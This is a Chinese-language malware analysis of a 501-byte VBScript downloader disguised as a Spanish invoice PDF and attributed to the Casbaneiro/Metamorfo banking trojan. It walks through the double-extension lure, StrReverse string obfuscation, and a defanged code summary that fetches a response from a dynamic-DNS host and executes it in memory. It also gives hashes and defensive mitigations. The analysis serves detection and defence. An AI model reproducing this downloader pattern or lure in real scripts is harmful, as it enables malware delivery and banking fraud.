# [sample] Windows 2023-11 Casbaneiro/Metamorfo 501 字节极简发票脚本 FACTURA.PDF.vbs（StrReverse 内存直执下载器实样）

* **攻击类型**：其他用户行为诱骗（双扩展名发票脚本投递与无文件内存执行下载器 · Initial Access / Execution） · 借西语电子发票双扩展名伪装诱导双击 `.vbs`，通过字符串逆序还原网络组件并直接内存执行远端响应载荷
* **活跃时间与地区**：2023-11-24（MalwareBazaar 首次捕获时间） · 面向拉丁美洲西语/葡语桌面终端（文件名采用西语发票词元 `FACTURA`）；具体受害国家、感染规模与涉案金额未在原档案披露
* **涉事软件与样本**：
  * **载体文件名与格式**：`FACTURAhdthkJ_j_kA(547).PDF.vbs`（Windows Script Host VBScript 脚本，体积 `501` 字节，文件头字节 `0x73657420`）
  * **恶意家族**：`Casbaneiro-Metamorfo-Banker`（MalwareBazaar 情报标签：`149.100.158.179, casbaneiro, MetaMorfo, vbs`）
  * **远端分发节点（已去活）**：`hxxp://dftssa[.]3utilities[.]com/03/?`（提交表单参数 `c=55`；情报标签关联 IP `149.100.158.179`）
  * **关键对抗特征**：使用 `StrReverse` 逆序还原 `microsoft.xmlhttp` 与 `get` 字符串并混插无意义变量赋值，直接对网络回包执行内存脚本解析
  * **SHA-256**：`bfbbad2bc98dd0793a48b2da0ed8dd0ed561040109b0f2aea24c7266d5de9de3`（加密归档包 ZIP SHA-256：`079599b909d561fbc68a2c782418fdfb15ba881b6763b4dde3080917de4cc397`）
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Casbaneiro-Metamorfo-Banker_bfbbad2bc98d_bfbbad2bc98dd0793a48b2da0ed8dd0ed561040109b0f2aea24c7266d5de9de3.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/Casbaneiro-Metamorfo-Banker_bfbbad2bc98dd079.vbs`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：西语电子发票双扩展名伪装投递

* **行为序列与强迫交互**：
  1. 攻击者将 501 字节恶意 VBScript 命名为 `FACTURAhdthkJ_j_kA(547).PDF.vbs`，利用“西语发票前缀 + 伪 `.PDF` 后缀 + 系统默认隐藏已知 `.vbs` 扩展名”的组合降低受众防备。
  2. 受害者在桌面文件管理器误以为是电子发票 PDF 文档并双击打开，实际直接触发 `wscript.exe` 解析运行该脚本。
* **真实诱骗原话 / 界面文案**：

> **【原文披露之交付文件名】**
> * 原样本归档记录原始交付文件名：`"FACTURAhdthkJ_j_kA(547).PDF.vbs"`（西语发票命名 `FACTURA`，原档案未披露配套外层邮件正文）

#### 阶段 2：字符串逆序拼装 COM 网络组件

* **行为序列与强迫交互**：
  1. 脚本首行通过字符串拼接与 `StrReverse` 逆序函数动态还原 `microsoft.xmlhttp` 组件名称，避免直接在源码中暴露网络组件关键字。
  2. 代码中同时穿插随机大写长变量名赋值语句（如 `XKSAUQQD...=PJNERGEG183016`）填充文本长度并打散语法结构。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（全程静默执行）。

#### 阶段 3：访问动态域名并无文件执行远端响应

* **行为序列与强迫交互**：
  1. 脚本继续通过 `StrReverse("teg")` 还原请求方法后，以同步模式向动态域名端点 `hxxp://dftssa[.]3utilities[.]com/03/?` 发送表单内容 `c=55`。
  2. 收到服务端响应后，脚本未将任何二阶段文件落盘，直接将响应正文传入内存脚本执行函数。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：远端银行木马部署与静态分析边界

* **行为序列与强迫交互**：
  1. 若远端控制节点存活，二阶段载荷进一步部署 `Casbaneiro`（`Metamorfo`）桌面银行木马以实施网银覆盖欺诈与剪贴板加密钱包替换（依据样本库归档情报）。
  2. 静态边界说明：本地 501 字节 `.vbs` 实样仅为纯后台无界面一阶段下载器，自身不包含任何网银覆盖窗体、密码输入控件或可运行二阶段恶意体。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（本地单样本无任何 UI 交互窗体）。

---

### 真实样本静态逆向与代码对抗特征

* **极简无文件倒序下载骨架（脱敏结构摘要）**：
  * 实样全长 `501` 字节（纯文本，首部 `0x73657420`），核心逻辑依托 `StrReverse` 逆序构造与响应直执（以下为已去活的脱敏结构抽象，非可运行载荷）：
```text
COM 组件拼装  : CreateObject(StrReverse("ptthlmx[.]tf"&"osorcim"))
无意义变量噪声: <长随机变量名>=PJNERGEG183016 / PDI542237
远端请求节点  : .open StrReverse("teg"), "hxxp://dftssa[.]3utilities[.]com/03/?<参数脱敏>" (提交 "c=55")
内存执行落点  : <通过脚本动态求值入口直接解析 responseText 占位>
```
* **对抗原理与防御缓解**：
  * **对抗原理**：将下载器压缩至极简 501 字节并彻底去除磁盘落地步骤，同时用 `.PDF.vbs` 双扩展名与 `StrReverse` 逆序字符串逃避基于明文 URL/关键字和可执行文件落盘的检测。
  * **防御缓解**：在企业终端默认开启“显示已知文件扩展名”或将 `.vbs`/`.vbe` 默认打开方式更改为文本编辑器；监控并阻断 `wscript.exe`、`cscript.exe` 访问动态域名（DDNS）及通过动态求值函数执行外部 HTTP 回包的行为。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本案基于原样本归档记录及本地落盘实样静态核验整理）。
* **真实下载样本**：
  * **MalwareBazaar 样本归档**：[https://bazaar.abuse.ch/sample/bfbbad2bc98dd0793a48b2da0ed8dd0ed561040109b0f2aea24c7266d5de9de3/](https://bazaar.abuse.ch/sample/bfbbad2bc98dd0793a48b2da0ed8dd0ed561040109b0f2aea24c7266d5de9de3/)（来源池：`live_malwarebazaar`；情报标签：`149.100.158.179, casbaneiro, MetaMorfo, vbs`；原始文件名 `FACTURAhdthkJ_j_kA(547).PDF.vbs`；首次捕获 `2023-11-24`）
  * **SHA-256**：`bfbbad2bc98dd0793a48b2da0ed8dd0ed561040109b0f2aea24c7266d5de9de3`（加密归档包 ZIP SHA-256：`079599b909d561fbc68a2c782418fdfb15ba881b6763b4dde3080917de4cc397`）
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Casbaneiro-Metamorfo-Banker_bfbbad2bc98d_bfbbad2bc98dd0793a48b2da0ed8dd0ed561040109b0f2aea24c7266d5de9de3.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/Casbaneiro-Metamorfo-Banker_bfbbad2bc98dd079.vbs`
  * **本地历史归档路径**：[bfbbad2bc98dd0793a48b2da0ed8dd0ed561040109b0f2aea24c7266d5de9de3.vbs](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/bfbbad2bc98dd079/bfbbad2bc98dd0793a48b2da0ed8dd0ed561040109b0f2aea24c7266d5de9de3.vbs)
